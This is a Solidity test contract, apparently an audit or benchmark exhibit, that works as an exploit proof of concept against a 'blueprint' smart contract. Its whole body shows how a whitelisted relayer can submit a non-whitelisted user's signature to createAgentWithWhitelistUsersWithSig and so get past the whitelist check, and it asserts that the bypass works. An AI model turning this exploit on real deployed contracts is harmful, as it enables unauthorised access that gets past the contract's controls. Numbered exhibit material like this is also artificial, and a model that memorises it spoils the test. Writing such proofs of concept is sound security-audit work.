// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        // Whitelist only the relayer; signer stays non-whitelisted.
        blueprint.addWhitelistAddress(relayer);

        // Give signer an NFT so the only blocker is the whitelist check.
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory prop = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        _attacker(relayer);
        vm.prank(relayer);
        bool ok = true;
        try blueprint.createAgentWithWhitelistUsersWithSig(pid, prop, address(0), url, 1, sig) {
        } catch {
            ok = false;
        }
        assertTrue(ok, "bypass failed: whitelist check applied to signer");
    }
}
